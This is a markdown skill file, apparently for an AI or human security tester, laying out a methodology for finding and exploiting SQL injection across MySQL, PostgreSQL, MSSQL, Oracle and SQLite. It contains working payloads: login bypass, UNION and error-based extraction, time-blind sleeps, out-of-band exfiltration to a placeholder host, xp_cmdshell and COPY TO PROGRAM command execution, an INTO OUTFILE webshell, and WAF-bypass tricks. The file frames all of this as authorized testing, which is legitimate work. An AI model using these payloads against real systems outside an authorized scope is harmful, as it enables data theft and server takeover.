---
name: hunt-sqli
description: "Hunt SQL Injection — error-based, UNION, boolean-blind, time-blind, stacked queries, second-order, and injection in non-obvious contexts (ORDER BY, LIMIT, column names, JSON/array operators, HTTP headers, GraphQL arguments). Covers MySQL/MariaDB, PostgreSQL, MSSQL, Oracle, and SQLite dialect differences, WAF/filter bypass, and the OOB/time gate for blind cases. SQLi reachable through a GraphQL argument is co-owned with hunt-graphql (prove the sink here). NoSQL operator injection is owned by hunt-nosqli. Use when a parameter reaches a SQL query — reflected DB errors, numeric/quoted-string context, search/filter/sort params, or ORM raw-query surfaces. Critical when it reads credentials/PII or reaches RCE via file write / xp_cmdshell."
sources: curated_methodology
report_count: 0
---

# HUNT-SQLI — SQL Injection

Classic injection, still one of the highest-severity findings on legacy and
hand-rolled-query surfaces. This playbook is for **authorized testing only**:
confirm the target is in scope before sending any destructive or stacked query.

## Crown Jewel Targets

SQLi is most valuable when it reads secrets, bypasses auth, or reaches the OS.

**Highest-value chains:**
- **Credential / PII dump** — `UNION SELECT` or blind extraction of `users`,
  `password_hash`, session tokens, API keys → account takeover (chain into
  [[hunt-ato]]).
- **Auth bypass** — `' OR 1=1-- -` in a login query logs in as the first row
  (often admin). Prove with a stable session, not just a 200.
- **RCE** — MSSQL `xp_cmdshell`, PostgreSQL `COPY ... TO PROGRAM` /
  `lo_import`, MySQL `INTO OUTFILE` webshell (writable webroot + `FILE` priv),
  Oracle `DBMS_SCHEDULER`. Almost always Critical.
- **File read** — MySQL `LOAD_FILE()`, PostgreSQL large objects → read config,
  `/etc/passwd`, cloud credentials.
- **Second-order** — payload stored (registration, profile) and executed later
  in a different query (admin report, batch job). Reflection ≠ required.

---

## Attack Surface Signals

### Param & Context Patterns
```
?id=1            numeric context       -> 1 AND 1=1 / 1 AND 1=2
?name=foo        single-quote string   -> foo' / foo'-- -
?sort=name       ORDER BY context      -> ,(select 1)   / ORDER BY 1..N
?page=1&per=10   LIMIT/OFFSET context  -> MySQL: injection after LIMIT via PROCEDURE ANALYSE / subquery
search / filter / q / where / column=  column-name or JSON-path context
Authorization / X-Forwarded-For / User-Agent / Referer / Cookie  header-sourced queries
GraphQL argument reaching a resolver that builds raw SQL (see [[hunt-graphql]])
```

### Stack Signals
| Signal | Likely dialect / vector |
|--------|-------------------------|
| `You have an error in your SQL syntax` | MySQL/MariaDB — error-based fast path |
| `unterminated quoted string` / `syntax error at or near` | PostgreSQL |
| `Unclosed quotation mark` / `Incorrect syntax near` | MSSQL |
| `ORA-01756` / `ORA-00933` | Oracle |
| ORM in bundles (Sequelize `.query`, Django `.raw`, `.extra`, Hibernate HQL string-concat) | raw-query surface |
| Numeric id that changes result set | boolean-blind friendly |
| Report/export/search endpoints | often hand-built SQL, weak coverage |

---

## Detection Methodology (false-positive discipline)

Order the probes so you never conclude on a single 500.

1. **Context probe (non-destructive).** Send a syntactically breaking then
   repairing pair and compare:
   - string: `foo'` (break) vs `foo''` or `foo'-- -` (repair) vs `foo` (baseline)
   - numeric: `1 AND 1=1` vs `1 AND 1=2`
   A *consistent* difference (error on break, baseline on repair) is the signal.
   A one-off 500 on a malformed value is **not** SQLi.

2. **Boolean-blind confirmation.** Two requests that differ only in a TRUE vs
   FALSE predicate must produce two *stable, reproducible* response states
   (length, status, a marker string). Re-run each twice — a flaky diff is noise.

3. **Time-blind confirmation (when blind and no boolean oracle).** Use a
   dialect-correct sleep gated on a predicate, and prove the delay tracks the
   predicate (TRUE → delay, FALSE → no delay), not just a slow endpoint. Run a
   0-second control first.
   - MySQL: `... AND IF(1=1,SLEEP(5),0)`  / `... AND SLEEP(5)`
   - PostgreSQL: `... AND 1=(SELECT 1 FROM PG_SLEEP(5))`
   - MSSQL: `...; WAITFOR DELAY '0:0:5'--`
   - Oracle: `... AND 1=(SELECT COUNT(*) FROM ALL_USERS,ALL_USERS,ALL_USERS) ` or `DBMS_LOCK.SLEEP`

4. **OOB gate for truly blind cases.** If neither boolean nor timing is clean,
   force an out-of-band DNS/HTTP callback carrying extracted data and *wait for
   the hit*. No callback = not proven. (See the OOB discipline in [[hunt-ssrf]].)
   - MySQL (Windows/UNC): `LOAD_FILE(CONCAT('\\\\',(SELECT @@version),'.oob.example.com\\x'))`
   - MSSQL: `master..xp_dirtree '\\'+(SELECT ...)+'.oob.example.com\x'`
   - Oracle: `UTL_HTTP.REQUEST` / `UTL_INADDR.GET_HOST_ADDRESS`
   - PostgreSQL: `COPY (SELECT '') TO PROGRAM 'nslookup ...'` (needs superuser)

5. **Dump proof.** For the report, extract one *verifiable, non-sensitive*
   marker (`@@version`, `current_database()`, a row count) rather than real
   PII — enough to prove read access without exfiltrating user data.

---

## Exploitation by Class

### UNION-based (fastest when output is reflected)
1. Find column count: `ORDER BY N` until it errors, or `UNION SELECT NULL,NULL,...`.
2. Find a string-typed, reflected column: replace each `NULL` with a marker.
3. Extract: `UNION SELECT NULL,concat(user,0x3a,version()),NULL-- -`.
4. Enumerate schema from `information_schema.tables` / `.columns` (MySQL/Pg/MSSQL),
   `all_tables`/`all_tab_columns` (Oracle), `sqlite_master` (SQLite).

### Error-based (output suppressed but errors reflected)
- MySQL: `extractvalue(1,concat(0x7e,(SELECT ...)))` / `updatexml`.
- MSSQL: `CONVERT(int,(SELECT ...))` — type-cast error leaks value.
- PostgreSQL: `CAST((SELECT ...) AS int)`.

### Boolean/time-blind
- Binary-search each character with `SUBSTRING`/`ASCII` + the oracle from the
  detection step. Automate carefully and rate-limit (respect the target noise
  governor).

### Stacked / high-impact (only with explicit authorization — may write state)
- MSSQL: `; EXEC xp_cmdshell 'whoami'--` (if enabled).
- MySQL: `UNION SELECT '<?php ...?>' INTO OUTFILE '/var/www/html/x.php'`.
- PostgreSQL ≥9.3: `COPY (SELECT '') TO PROGRAM 'id'`.

---

## WAF / Filter Bypass (use only when a real block is confirmed)
- Case & comment: `UnIoN/**/SeLeCt`, `/*!50000UNION*/`.
- Whitespace: `/**/`, `%09`, `%0a`, `%a0`, parentheses `UNION(SELECT(1))`.
- Quote-free: hex literals `0x61646d696e`, `CHAR(97,...)`, numeric context.
- Keyword-free predicates: `LIKE`, `REGEXP`, `BETWEEN`, `||`/`+` concatenation.
- Encoding layers: double URL-encode, JSON unicode `'`, over-long UTF-8.
- Logic: `OR 1 LIKE 1`, `&&` for `AND`, `!0` for `1`.

## Source-code Signals (grey/white-box)
```
grep -rnE "SELECT .*\+|query\(.*\$|f\"SELECT|String\.format.*SELECT|\.raw\(|\.extra\(|execute\(.*%|\$\{.*\}.*FROM"
```
Flag any query built by string concatenation / f-string / template with request
data. Parameterized queries (`?`, `$1`, named binds) and ORM query builders are
the safe pattern.

---

## Severity & Reporting
- **Critical**: credential/PII read, auth bypass, RCE/file-write, or any dump of
  another tenant's data.
- **High**: confirmed data read limited to non-sensitive tables, or blind SQLi
  proven by OOB/time with no business data reached yet.
- **Medium**: injection confirmed (error/boolean) but strictly no data crosses a
  trust boundary and no escalation path demonstrated.

Bind the exact request/response proving the oracle (break vs repair, TRUE vs
FALSE, or the OOB callback log). A report that says "the endpoint 500s on a
quote" without a working oracle is a false positive — do not submit it.

## Hand-off Chains
- Read credentials/tokens → [[hunt-ato]] to prove takeover.
- Injection via a GraphQL argument → co-own with [[hunt-graphql]].
- If the backend turns out to be a document store, not SQL → [[hunt-nosqli]].
- File read reaching app source / secrets → [[hunt-source-leak]].
